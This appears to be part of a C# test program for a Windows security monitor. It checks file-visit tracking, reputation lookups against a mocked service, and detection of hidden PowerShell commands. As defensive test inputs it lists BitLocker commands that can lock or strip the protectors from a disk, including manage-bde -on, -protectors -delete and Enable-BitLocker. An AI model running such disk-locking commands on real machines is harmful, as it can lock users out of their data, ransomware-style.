        Check("half an hour later it is no longer about these files", count("guard", Severity.Red) == 1);
        e.Visited(p, box + @"\three.pdf", box);
        Check("the next time is counted from the start", p.VisitFiles.Count == 1 && p.VisitSent.Count == 0 && p.VisitTold == null);

        var editor = Start(e, 0, @"C:\Apps\editor.exe");
        e.Visited(e.Find(editor)!, box + @"\one.pdf", box);
        e.OnSend(editor, Out1, 443, 500_000);
        Check("a program you allowed is noted and gives no such signal", count("guard", Severity.Red) == 1);

        using var store = new Store(Path.Combine(temp, "visits.db"));
        e.Visits.Save(store, now: true);
        e.Visited(p, box + @"\one.pdf", box);
        e.Visits.Save(store, now: true);
        var seen = store.Visits(DateTime.Today, DateTime.Today);
        Check("three files through Explorer, one through the editor, each once", seen.Count == 2 && seen.Single(v => v.Image.EndsWith("explorer.exe")).Files == 3 && seen.Single(v => v.Image.EndsWith("editor.exe")).Today == 1);

        Check("the signal names the files", ((string)last!["what"]!).Contains("two.pdf") && ((string)last["what"]!).Contains("one.pdf"));
        string[] Names() => System.Text.Json.JsonSerializer.SerializeToNode(e.Visits.Names(box))!.AsArray().Select(n => (string)n!["File"]!).ToArray();
        Check("the names: the newest first, each once for a program", Names() is ["one.pdf", "one.pdf", "three.pdf", "two.pdf"]);
        for (var i = 0; i < 60; i++) e.Visits.Count(box, p.Image, box + $@"\sub\{i}.pdf", DateTime.Now);
        Check("the last 50, with the folder inside", Names() is { Length: GuardVisits.MaxNames } many && many[0] == @"sub\59.pdf");
        Check("another folder has its own", System.Text.Json.JsonSerializer.SerializeToNode(e.Visits.Names(@"D:\Other"))!.AsArray().Count == 0);
        e.Visits.Save(store, now: true);
        Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
        Check("no name is written to the disk", Directory.GetFiles(temp, "visits.db*").All(f =>
        {
            using var file = new FileStream(f, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete);
            using var text = new StreamReader(file, Encoding.Latin1);
            return !text.ReadToEnd().Contains("59.pdf");
        }));

        // Opened is not read; mapped into memory is.
        e.Visits.Opened(70, p, box + @"\four.pdf", box);
        Check("closed without reading", e.Visits.Closed(70, 700) == null && e.Visits.Read(70) == null);
        e.Visits.Opened(71, p, box + @"\four.pdf", box);
        Check("read once", e.Visits.Read(71) != null && e.Visits.Read(71) == null);
        e.Visits.Opened(72, p, box + @"\four.pdf", box);
        e.Visits.Mapped(p.Pid, 720);
        Check("mapped is read too", e.Visits.Closed(72, 720) != null);
        store.Clean(DateTime.Now.AddDays(GuardVisits.KeepDays + 2));
        Check("old ones go", store.Visits(DateTime.Today.AddDays(-9), DateTime.Today).Count == 0);
    });

    // --- A disk locked with Windows' own tool ---
    foreach (var bad in new[] { "manage-bde -on C: -RecoveryPassword", "\"C:\\Windows\\System32\\manage-bde.exe\" -protectors -delete D:", "manage-bde.exe -lock D: -ForceDismount", "cmd /c manage-bde -protectors -add C: -pw",
                 "manage-bde /changepassword D:", "powershell Enable-BitLocker -MountPoint C: -PasswordProtector", "powershell -c \"(Get-WmiObject Win32_EncryptableVolume).ProtectKeyWithPassphrase('a','b')\"" })
        Check($"locks a disk: {bad}", Rules.DangerousCommand(bad) is { Sev: Severity.Red } d && Rules.Advice(d.Text).Todo.Contains("BitLocker"));
    foreach (var fine in new[] { "manage-bde -status D:", "manage-bde -protectors -get C:", "manage-bde -unlock D: -pw", "powershell Get-BitLockerVolume", "manage-bde -protectors -get C: | find \"-add\"", "notepad C:\\notes\\manage-bde.txt" })
        Check($"only asks: {fine}", Rules.DangerousCommand(fine) == null);
    With((e, count) =>
    {
        var tool = Start(e, 0, @"C:\Apps\strange.exe");
        Start(e, tool, @"C:\Windows\System32\manage-bde.exe", "manage-bde -status C:");
        Check("asking about BitLocker is no signal", count("command", Severity.Red) == 0);
        Start(e, tool, @"C:\Windows\System32\manage-bde.exe", "manage-bde -on C: -pw");
        Check("locking is a red one, and says who did it", count("command", Severity.Red) == 1 && ((string)last!["what"]!).Contains("strange.exe") && ((string)last["todo"]!).Contains("BitLocker"));
        Check("other dangerous commands keep their own advice", !Rules.Advice("something else").Todo.Contains("BitLocker"));
    });

    // --- An unknown program is looked up when it first starts (nobody is really asked here) ---
    {
        using var store = new Store(Path.Combine(temp, "firststart.db"));
        var config = new Config { LearningDays = 0 };
        var bus = new SignalBus(store, () => config);
        var asked = new System.Collections.Concurrent.ConcurrentQueue<string>();
        var real = FileCheck.Ask;
        var offline = false;
        string Exe(string name) { var f = Path.Combine(temp, name); File.WriteAllText(f, "not signed " + name); return f; }
        string Sha(string f) => Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(File.ReadAllBytes(f))).ToLowerInvariant();
        var (clean, harmful, old) = (Exe("clean.exe"), Exe("harmful.exe"), Exe("old.exe"));
        var harmfulSha = Sha(harmful);
        FileCheck.Ask = (sha, _) =>
        {
            asked.Enqueue(sha);
            if (offline) throw new HttpRequestException("offline");
            return (System.Net.HttpStatusCode.OK, "{\"data\":{\"attributes\":{\"last_analysis_stats\":{\"malicious\":" + (sha == harmfulSha ? 40 : 0) + ",\"suspicious\":0,\"harmless\":0,\"undetected\":30}}}}");
        };
        bool Soon(Func<bool> what) { for (var i = 0; i < 100 && !what(); i++) Thread.Sleep(50); return what(); }
        try
        {
            FileCheck.Start(bus);
            using var look = new Inspector(bus);
            Proc P(string f) => new() { Pid = 7, Image = f };
            look.Started(P(clean), baseline: false);
            Soon(() => store.GetProgram(clean) != null);
            Check("without a key nobody is asked", asked.IsEmpty && FileCheck.Known(store, clean) == null);
            FileCheck.SetKey(new string('a', 64));
            look.Started(P(old), baseline: true);
            look.Started(P(harmful), baseline: false);
            Check("a harmful one is a red signal at its first start", Soon(() => store.Signals(0, 0, 9, 0, true).Any(s => (string)s["kind"]! == "known-bad-file" && (long)s["severity"]! == 2)));
            Check("one that was already running is not new", !asked.Contains(Sha(old)));
            FileCheck.Later(clean, null, start: true);
            Check("a clean one is only noted", Soon(() => FileCheck.Known(store, clean) != null) && store.Signals(0, 0, 9, 0, true).Count == 1);
            File.AppendAllText(clean, "changed");
            Check("a changed file has no old answer", FileCheck.Known(store, clean) == null);
            offline = true;
            FileCheck.Later(old, null, start: true);
            Check("without internet it is asked", Soon(() => asked.Contains(Sha(old))));
            Thread.Sleep(200);
            offline = false;
            FileCheck.Later(old, null);
            Check("and asked again at the next occasion", Soon(() => FileCheck.Known(store, old) != null));
            store.Clean(DateTime.Now);
            var stays = FileCheck.Known(store, old) != null;
            store.Clean(DateTime.Now.AddDays(91));
            Check("old answers go with the old records", stays && FileCheck.Known(store, old) == null);
        }
        finally { FileCheck.SetKey(null); FileCheck.Ask = real; }
    }
    Check("in quotes too", Rules.HiddenCommand($"pwsh -ec \"{hidden}\"")?.StartsWith("Write-Output") == true);
    Check("under another name too", Rules.HiddenCommand($"renamed.exe -ec {hidden}")?.StartsWith("Write-Output") == true);
    Check("grep -e LongWord is not a hidden command", Rules.HiddenCommand("grep -e SomeVeryLongSearchWord12 file.txt") == null);
    Check("the installer's messages are in the language of its window", Setup.Language(["install-release", "x", "--quiet", "--lang", "bg"]) == "bg" && Setup.Language(["--lang", "en"]) == "en");
    Check("without a language, or with none after it, it is that of Windows", Setup.Language(["uninstall"]) == System.Globalization.CultureInfo.CurrentUICulture.TwoLetterISOLanguageName && Setup.Language(["--lang"]).Length == 2);
    Check("-ExecutionPolicy is not a hidden command", Rules.HiddenCommand(@"powershell -ExecutionPolicy Bypass -File C:\scripts\some-long-name.ps1") == null);
}
finally
{
    Console.SetOut(output);
    Trust.SignerOf = realSigner;
    Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
    try { Directory.Delete(temp, true); } catch { }
}

// The programs really installed here (only shown: every computer has others).
foreach (var path in args)
    Console.WriteLine($"{(Trust.Genuine(path) ? "genuine " : "not     ")} {path}  [{Native.Signer(path)}]");
Console.WriteLine(failed == 0 ? "\nAll checks passed." : $"\n{failed} checks FAILED.");
return failed == 0 ? 0 : 1;

/// <summary>A watcher over made-up entries.</summary>
internal sealed class Shelf : Watcher
{
    public readonly Dictionary<string, string> Now = new();
    public Shelf(SignalBus bus) : base(bus) { }
    public override string Name => "shelf";
    protected override Dictionary<string, string> Look() => new(Now);
    public Func<string, bool> Hidden = _ => false;
    protected override bool OutOfSight(string key) => Hidden(key);
    protected override void Added(string key, string value) => Tell(key, value);
    protected override void Changed(string key, string before, string after) => Tell(key, after);
    private void Tell(string key, string value) => Bus.Raise(new Signal
    {
        Kind = "autorun", Severity = value == "RED" ? Severity.Red : Severity.Yellow, Title = key, What = key + " " + value, Why = "", Todo = "", Key = $"autorun|{key}|{value}|{Guid.NewGuid()}",
    });
}
